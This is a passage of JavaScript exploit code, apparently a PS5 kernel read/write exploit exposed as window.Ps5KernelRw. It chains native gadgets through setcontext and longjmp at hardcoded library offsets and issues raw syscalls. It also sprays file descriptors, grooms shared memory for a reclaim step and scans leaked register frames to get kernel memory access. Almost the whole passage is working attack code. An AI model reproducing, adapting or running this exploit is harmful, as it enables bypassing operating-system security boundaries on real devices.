                failEarly('PIPE_FD_RANGE_' + pipePRfd + '_' + pipePWfd);
                return null;
              }
              note(`pipe fds r=${pipePRfd} w=${pipePWfd}`);
              const measureBase = (att) => [
                sysTask(
                  92,
                  [pipePRfd, 3, 0],
                  (t) => {
                    if (t.ok) pipeBaseFl = Number(t.result & 0xffffffffn) >>> 0;
                  },
                  null,
                  false,
                  2,
                ),
                jsTask(() => {
                  if (pipeBaseFl !== -1) {
                    note(`pipeBaseFl=0x${pipeBaseFl.toString(16)}`);
                    tryCand(0);
                    return null;
                  }
                  if (att < 4) {
                    tasks.splice(task_index + 1, 0, ...measureBase(att + 1));
                    return null;
                  }
                  failEarly('PIPE_BASE_FL_MISS');
                  return null;
                }),
              ];
              tasks.splice(task_index + 1, 0, ...measureBase(0));
              return null;
            }),
          );
        };

        const tVic = openWithDiffTasks(
          () => [{ sysno: 482, args: [1, 0x202, 0x180, 0, 0, 0] }],
          (nw) => {
            pvFd = nw.length ? nw[0] : -1;
          },
        );
        tasks.splice(
          task_index + 1,
          0,
          ...tVic,
          jsTask(() => {
            note(`P730 full pvFd=${pvFd}`);
            if (pvFd <= 0) {
              failEarly('PV_FD_BAD');
              return null;
            }
            const seq = [
              batchTask([{ sysno: 480, args: [cmd_shm_fd, 0x40000, 0, 0, 0, 0] }]),
              batchTask(
                [
                  { sysno: 477, args: [cmd_va, 0x40000, 0x33, 0x11, cmd_shm_fd, 0] },
                  { sysno: 78, args: [cmd_va, 0x40000, stage.backing + 0xdb30, 0, 0, 0] },
                ],
                {
                  pre: () => {
                    stage_raw[0xdb30] = 0x55;
                  },
                  post: () => {
                    cmd_map_ok = stage_raw[0xdb30] !== 0x55;
                  },
                },
              ),
              batchTask([{ sysno: 480, args: [pvFd, VLEN, 0, 0, 0, 0] }]),
            ];
            const patPre = () => {
              for (let i = 0; i < 0x4000; i++) stage_raw[0x10000 + i] = 0x41;
            };
            for (let b = 0; b < 128; b += 24) {
              const ops = [];
              for (let k = 0; k < Math.min(24, 128 - b); k++)
                ops.push({ sysno: 4, args: [pvFd, stage.backing + 0x10000, 0x4000, 0, 0, 0] });
              seq.push(batchTask(ops, { pre: patPre }));
            }
            seq.push(
              batchTask(
                [
                  { sysno: 477, args: [cmdP, 0x10000, 0x13, 0x1012, -1n, 0] },
                  { sysno: 477, args: [dstP, 0x200000, 0x33, 0x1012, -1n, 0] },
                  { sysno: 477, args: [vVaP, VLEN, 0x11, 0x12, pvFd, 0] },
                  { sysno: 78, args: [vVaP, VLEN, stage.backing + 0xdb40, 0, 0, 0] },
                ],
                {
                  pre: () => {
                    for (let i = 0; i < 32; i++) stage_raw[0xdb40 + i] = 0x55;
                  },
                  post: () => {
                    let ch = 0;
                    for (let i = 0; i < 32; i++) if (stage_raw[0xdb40 + i] !== 0x55) ch++;
                    victim_map_ok = ch > 0;
                    note(`P730 full maps cmdOk=${cmd_map_ok} vicMinc=${ch}/32`);
                  },
                },
              ),
              sysTask(
                203,
                [vVaP, VLEN, 0, 0, 0, 0],
                (t) => {
                  mlRv = Number(t.result & 0xffffffffn);
                },
                null,
                true,
              ),
              makeBulkReadTask(),
            );

            const sampT = batchTask([], {});
            sampT.pre = () => {
              const ops = [];
              for (let k = 0; k < 16; k++)
                ops.push({
                  fn: ctxMemcpyAddr,
                  args: [stage.backing + 0x15400 + k * 0x10, dstP + k * 8 * 0x4000, 16],
                });
              sampT.ops = ops;
            };
            sampT.post = () => {
              warmPat = 0;
              for (let k = 0; k < 16; k++) if (q64at(0x15400 + k * 0x10) === 0x4141414141414141n) warmPat++;
            };
            seq.push(sampT);

            seq.push(batchTask([{ sysno: 687, args: [stage.backing + 0x15880, 0, 0, 0, 0, 0] }]));
            seq.push(
              jsTask(() => {
                const firstFd = Math.max(
                  stage_view.getInt32(0x15880, true),
                  stage_view.getInt32(0x15884, true),
                );
                const baseDups = Math.max(0, 1990 - (firstFd + 1));
                const gseq = [];
                for (let d = 0; d < baseDups; d += 24) {
                  const cnt = Math.min(24, baseDups - d),
                    ops = [];
                  for (let i = 0; i < cnt; i++) ops.push({ sysno: 41, args: [cmd_shm_fd, 0, 0, 0, 0, 0] });
                  gseq.push(batchTask(ops));
                }
                const openArr = new Uint8Array(2048);
                for (let s = 0; s < 2048; s += 23) {
                  const n = Math.min(23, 2048 - s);
                  const ft = batchTask([], {
                    pre: () => {
                      const ops = [{ fn: ctxMemsetAddr, args: [stage.backing + 0x10000, 0xaa, 23 * 0x100] }];
                      for (let i = 0; i < n; i++)
                        ops.push({
                          sysno: 189,
                          args: [s + i, stage.backing + 0x10000 + i * 0x100, 0, 0, 0, 0],
                        });
                      ft.ops = ops;
                    },
                    post: () => {
                      for (let i = 0; i < n; i++) {
                        const base = 0x10000 + i * 0x100;
                        let open = false;
                        for (let b2 = 0; b2 < 0x60; b2++)
                          if (stage_raw[base + b2] !== 0xaa) {
                            open = true;
                            break;
                          }
                        openArr[s + i] = open ? 1 : 0;
                      }
                    },
                  });
                  gseq.push(ft);
                }
                gseq.push(
                  jsTask(() => {
                    let openCnt = 0;
                    for (let i = 0; i < 2048; i++) openCnt += openArr[i];
                    const needFill = 2048 - openCnt;
                    note(
                      `pre-grow warmPat=${warmPat}/16 ml=${mlRv} open0..2047=${openCnt} needFill=${needFill}`,
                    );
                    if (needFill < 0 || needFill > 2048 || warmPat < 8 || mlRv !== 0) {
                      failEarly('PREGROW_BAD');
                      return null;
                    }
                    const ft = [];
                    for (let d = 0; d < needFill; d += 24) {
                      const cnt = Math.min(24, needFill - d),
                        ops = [];
                      for (let i = 0; i < cnt; i++)
                        ops.push({ sysno: 41, args: [cmd_shm_fd, 0, 0, 0, 0, 0] });
                      ft.push(batchTask(ops));
                    }

                    let mpcRv = -1,
                      mpgRv = -1;
                    ft.push(
                      sysTask(
                        74,
                        [vVaP, VLEN, 0x13, 0, 0, 0],
                        (t) => {
                          mpcRv = Number(t.result & 0xffffffffn);
                        },
                        null,
                        true,
                        1,
                      ),
                    );
                    ft.push(
                      sysTask(
                        74,
                        [vVaP, VLEN, 0x33, 0, 0, 0],
                        (t) => {
                          mpgRv = Number(t.result & 0xffffffffn);
                        },
                        null,
                        true,
                        1,
                      ),
                    );
                    const crit = batchTask(
                      [
                        { sysno: 83, args: [0, stage.backing + 0xd600, 0, 0, 0, 0] },
                        { sysno: 480, args: [pvFd, 0, 0, 0, 0, 0] },
                        ...Array.from({ length: 22 }, () => ({
                          sysno: 41,
                          args: [cmd_shm_fd, 0, 0, 0, 0, 0],
                        })),
                      ],
                      {
                        pre: () => {
                          for (let i = 0; i < 0x20; i++) stage_raw[0xd600 + i] = 0;
                        },
                      },
                    );
                    ft.push(crit);

                    const extraOps = [];
                    for (let i = 0; i < 278; i++)
                      extraOps.push({ sysno: 41, args: [cmd_shm_fd, 0, 0, 0, 0, 0] });
                    for (let d = 0; d < extraOps.length; d += 24)
                      ft.push(batchTask(extraOps.slice(d, d + 24)));
                    ft.push(makeTimerTask(50));
                    ft.push(
                      jsTask(() => {
                        note(`reclaim done mpc=${mpcRv} mpg=${mpgRv} -> bulk PAY scan`);
                        afterReclaimStart();
                        return null;
                      }),
                    );
                    tasks.splice(task_index + 1, 0, ...ft);
                    return null;
                  }),
                );
                tasks.splice(task_index + 1, 0, ...gseq);
                return null;
              }),
            );
            tasks.splice(task_index + 1, 0, ...seq);
            return null;
          }),
        );
      };
      //#region Kernel R/W task queue
      tasks.push(
        batchTask([{ sysno: 477, args: [scratch_addr, 0x80000, 3, 0x5012, -1n, 0] }]),
        batchTask([{ sysno: 78, args: [scratch_addr, 0x80000, stage.backing + 0xdb40, 0, 0, 0] }], {
          pre: () => {
            for (let i = 0; i < 32; i++) stage_raw[0xdb40 + i] = 0x55;
          },
          post: () => {
            let changed = 0;
            for (let i = 0; i < 32; i++) if (stage_raw[0xdb40 + i] !== 0x55) changed++;
            scratch_ok = changed > 0;
          },
        }),
        batchTask(
          [
            { sysno: 416, args: [14, stage.backing + 0xd600, stage.backing + 0xd700, 0, 0, 0] },
            { sysno: 416, args: [14, 0, stage.backing + 0xd780, 0, 0, 0] },
            { sysno: 340, args: [3, stage.backing + 0xd6c0, 0, 0, 0, 0] },
          ],
          {
            pre: () => {
              for (let i = 0; i < 0x20; i++) {
                stage_raw[0xd600 + i] = 0;
                stage_raw[0xd700 + i] = 0xaa;
                stage_raw[0xd780 + i] = 0xaa;
              }
              for (let i = 0; i < 16; i++) stage_raw[0xd6c0 + i] = 0;
              putQ(0xd600, ctxLkb + 0xf890);
            },
            post: () => {
              sig_ok = q64at(0xd780) === BigInt(ctxLkb + 0xf890);
            },
          },
        ),
        batchTask(
          [
            { sysno: 83, args: [0, stage.backing + 0xd600, 0, 0, 0, 0] },
            { sysno: 83, args: [0, 0, stage.backing + 0xd680, 0, 0, 0] },
          ],
          {
            pre: () => {
              putQ(0xd600, 0);
              putQ(0xd608, 50);
              putQ(0xd610, 0);
              putQ(0xd618, 50);
              for (let i = 0; i < 0x20; i++) stage_raw[0xd680 + i] = 0;
            },
            post: () => {
              timer_armed = q64at(0xd690) !== 0n || q64at(0xd698) !== 0n;
            },
          },
        ),
        jsTask(() => {
          if (!scratch_ok || !sig_ok || !timer_armed) {
            failEarly('SETUP');
            return null;
          }
          note(`setup ok scrOk=${scratch_ok} sigOk=${sig_ok} timer=${timer_armed}`);
          return null;
        }),
        batchTask([], {
          pre: () => {
            buildChainTail();
            const ops = [];
            for (let k = 0; k < 8; k++) {
              const tOff = 0x10000 + k * 0x20;
              const slotAddr = scratch_addr + (k + 1) * 0x4000 + 0x3f00;
              const nextU = k + 1 < 8 ? stage.backing + 0x1c400 + (k + 1) * 0x500 : stage.backing + U_JS_OFF;
              putQ(tOff, ctxG1);
              putQ(tOff + 8, nextU);
              putQ(tOff + 0x10, ctxSetcontext);
              ops.push({ fn: ctxMemcpyAddr, args: [slotAddr, stage.backing + tOff, 24] });
            }
            tasks[task_index].ops = ops;
          },
        }),
      );
      const openWithDiffTasks = (buildOps, cb) => {
        const pairRef = { preList: [] };
        const pre = { t: 'snap', c: 0, all: [], isPreSnap: true, pairRef };
        const post = { t: 'snap', c: 0, all: [], isPostDiff: true, pairRef };
        const run = batchTask([], {});
        run.pre = () => {
          run.ops = buildOps();
        };
        post.fnAfter = (nw) => cb(nw);
        return [pre, run, post];
      };
      tasks.push(
        jsTask(() => {
          const t1 = openWithDiffTasks(
            () => [{ sysno: 482, args: [1, 0x202, 0x1ff, 0, 0, 0] }],
            (nw) => {
              cmd_shm_fd = nw.length ? nw[0] : -1;
            },
          );
          const t2 = openWithDiffTasks(
            () => [{ fn: ctxLkb + 0x27a30, args: [stage.backing + 0xda00, 2, 0] }],
            (nw) => {
              gc_fd = nw.length ? nw[0] : -1;
            },
          );
          const t3 = openWithDiffTasks(
            () => [{ sysno: 482, args: [1, 0x202, 0x1ff, 0, 0, 0] }],
            (nw) => {
              victim_fd = nw.length ? nw[0] : -1;
            },
          );
          tasks.splice(
            task_index + 1,
            0,
            ...t1,
            ...t2,
            ...t3,
            jsTask(() => {
              note(`fds shm=${cmd_shm_fd} gc=${gc_fd} vic=${victim_fd}`);
              if (cmd_shm_fd <= 0 || gc_fd <= 0 || victim_fd <= 0) {
                failEarly('FDS');
                return null;
              }
              runFullP730Krw();
              return null;
            }),
          );
          return null;
        }),
      );
      runner = {
        pre: () => {
          const T = tasks[task_index];
          if (!T) return safeNoop();
          if (T.t === 'js') return safeNoop();
          if (T.t === 'snap') {
            const wArg = s2BuildFstatBatch(3 + T.c * 24, 24);
            return { wArg, wFn: ctxSetcontext };
          }
          if (T.t === 'batch') {
            if (T.pre) T.pre();
            if (!T.ops || !T.ops.length)
              T.ops = [{ fn: ctxMemsetAddr, args: [stage.backing + 0xdbf0, 0, 8] }];
            const b = buildNativeChain(T.ops);
            return { wArg: b || stage.backing + U_CALL_OFF, wFn: ctxSetcontext };
          }
          if (T.t === 'sys') {
            if (T.sub === 'clear') {
              const ops = [];
              for (let k = 0; k < 8; k++)
                ops.push({ fn: ctxMemsetAddr, args: [scratch_addr + (k + 1) * 0x4000, 0, 0x3f00] });
              const b = buildNativeChain(ops);
              return { wArg: b || stage.backing + U_CALL_OFF, wFn: ctxSetcontext };
            }
            if (T.sub === 'run') {
              if (T.preRun) T.preRun();
              buildChainTail();
              const a = T.args;
              for (let k = 0; k < 8; k++) {
                const isTgt = !T.single || k === 0;
                const uOff = 0x1c400 + k * 0x500;
                writeUBase(uOff);
                stage_write64(stage_view, uOff + 0x48, isTgt ? (a[0] !== undefined ? a[0] : 0) : 0x77770000);
                stage_write64(stage_view, uOff + 0x50, isTgt ? (a[1] !== undefined ? a[1] : 0) : 0);
                stage_write64(stage_view, uOff + 0x58, isTgt ? (a[2] !== undefined ? a[2] : 0) : 0);
                stage_write64(stage_view, uOff + 0x60, isTgt ? (a[3] !== undefined ? a[3] : 0) : 0);
                stage_write64(stage_view, uOff + 0x90, isTgt ? (a[3] !== undefined ? a[3] : 0) : 0);
                stage_write64(stage_view, uOff + 0x68, isTgt ? (a[4] !== undefined ? a[4] : 0) : 0);
                stage_write64(stage_view, uOff + 0x70, isTgt ? (a[5] !== undefined ? a[5] : 0) : 0);
                stage_write64(stage_view, uOff + 0x78, isTgt ? T.sysno : 20);
                stage_write64(stage_view, uOff + 0xe0, ctxTramp);
                stage_write64(stage_view, uOff + 0xf8, scratch_addr + (k + 1) * 0x4000 + 0x3f00);
              }
              return { wArg: stage.backing + 0x1c400, wFn: ctxSetcontext };
            }
            const ops = [];
            for (let k = 0; k < 8; k++) {
              ops.push({
                fn: ctxMemcpyAddr,
                args: [stage.backing + 0x8c00 + k * 0x1400, scratch_addr + (k + 1) * 0x4000 + 0x2b00, 0x1400],
              });
            }
            const b = buildNativeChain(ops);
            return { wArg: b || stage.backing + U_CALL_OFF, wFn: ctxSetcontext };
          }
          return safeNoop();
        },
        post: () => {
          const T = tasks[task_index];
          if (!T) return { done: true, verdict: 'KRW_NO_TASKS', kind: 'fail' };
          if (!time_aborted && Date.now() - start_ms > 30000) {
            const isEnd = T.t === 'js' && T.fn && T === tasks[tasks.length - 1];
            if (!isEnd) {
              time_aborted = true;
              failEarly('TIME_BUDGET');
              return { next: true };
            }
          }
          if (T.t === 'snap') {
            for (let fd = 3 + T.c * 24; fd < 3 + (T.c + 1) * 24; fd++) if (s2FstatIsOpen(fd)) T.all.push(fd);
            T.c++;
            if (T.c < 3) return { next: true, sameTask: true };
            let nwList = [];
            if (T.isPostDiff) {
              const preL = (T.pairRef && T.pairRef.preList) || [];
              nwList = T.all.filter((fd) => preL.indexOf(fd) < 0);
              if (T.fnAfter) T.fnAfter(nwList);
            } else if (T.isPreSnap) {
              if (T.pairRef) T.pairRef.preList = T.all.slice();
            }
            task_index++;
            return { next: true };
          }
          if (T.t === 'js') {
            const r = T.fn ? T.fn() : null;
            if (r && r.done) return r;
            task_index++;
            return { next: true };
          }
          if (T.t === 'batch') {
            if (T.post) T.post();
            task_index++;
            return { next: true };
          }
          if (T.t === 'sys') {
            if (T.sub === 'clear') {
              T.sub = 'run';
              return { next: true };
            }
            if (T.sub === 'run') {
              T.sub = 'copy';
              return { next: true };
            }
            const expectRip = BigInt(ctxTramp + 5);
            const scanN = T.single ? 1 : 8;
            for (let k = 0; k < scanN; k++) {
              const base = 0x8c00 + k * 0x1400,
                end = base + 0x1400 - 0x120;
              for (let u = base; u <= end; u += 8) {
                if (stage_view.getBigUint64(u + 0x108, true) !== 0x480n) continue;
                if (stage_view.getBigUint64(u + 0xe0, true) !== expectRip) continue;
                T.accVals.push(stage_view.getBigUint64(u + 0x78, true).toString(16));
                if (T.single) break;
              }
            }
            T.tries++;
            if (T.accVals.length >= (T.minF || 2) || T.tries >= 40) {
              const hm = new Map();
              for (const v of T.accVals) hm.set(v, (hm.get(v) || 0) + 1);
              let mode = '0',
                bestN = 0;
              for (const [k, cnt] of hm)
                if (cnt > bestN) {
                  bestN = cnt;
                  mode = k;
                }
              T.result = BigInt('0x' + mode);
              T.ok = T.accVals.length > 0;
              T.frames = T.accVals.length;
              T.sub = 'clear';
              T.tries = 0;
              T.accVals = [];
              if (T.onDone) T.onDone(T);
              task_index++;
            } else {
              T.sub = 'clear';
            }
            return { next: true };
          }
          task_index++;
          return { next: true };
        },
      };

      //#region K1 trigger loop
      for (let si = 0; si < stL.length; si++) {
        let wArg = stage.backing + JMPBUF_ORIG;
        let wFn = si === 0 ? sjAddr : ljAddr;
        if (true && stL[si] === 'k10') {
          const kr = runner.pre();
          wArg = kr.wArg;
          wFn = kr.wFn;
        } else if (stL[si] === 'lj') {
          stage_write64(stage_view, wOff + 16, ljAddr);
        }
        stage_write64(stage_view, wOff + 8, wArg);
        stage_write64(stage_view, wOff + 16, wFn);
        triggerK1(wArg, wFn);
        if (stL[si] === 'sj') {
          const rip = readStageQword(JMPBUF_ORIG);
          const rsp = readStageQword(JMPBUF_ORIG + 0x10);
          const cw = stage_view.getUint16(JMPBUF_ORIG + 0x40, true);
          const mx = stage_view.getUint16(JMPBUF_ORIG + 0x44, true);
          const ok = rip >= module && rip < module + 0x8000000 && rsp && cw > 0 && mx > 0;
          beacon(
            'V86-SJ',
            `ok=${ok}|rip=0x${hex64(rip)}|rsp=0x${hex64(rsp)}|cw=0x${hex32(cw)}|mx=0x${hex32(mx)}`,
          );
          flush_beacons();
          if (!ok) break;
        } else if (stL[si] === 'lj') {
          beacon('V86-LJ', 'returned');
          flush_beacons();
        } else if (true && stL[si] === 'k10') {
          const kr = runner.post();
          if (kr && kr.done) {
            flush_beacons();

            k1ClonePtr = 0;
            verdict(kr.verdict, kr.kind);
            return;
          }
          stL.splice(si + 1, 0, 'k10');
          flush_beacons();
        }
      }
      k1ClonePtr = 0;
      beacon('V86-DONE', 'no capture');
      flush_beacons();

      verdict('CTXLIB_INCOMPLETE', 'fail');
      return;
    } catch (e) {
      k1ClonePtr = 0;
      beacon('KRW-EXC', String((e && e.stack) || e).slice(0, 240));
      flush_beacons();
      verdict(
        'KRW_EXC_' +
          String((e && e.message) || e)
            .slice(0, 40)
            .replace(/[^A-Za-z0-9_]/g, '_'),
        'fail',
      );
      return;
    }
  }

  window.Ps5KernelRw = { run };
})();
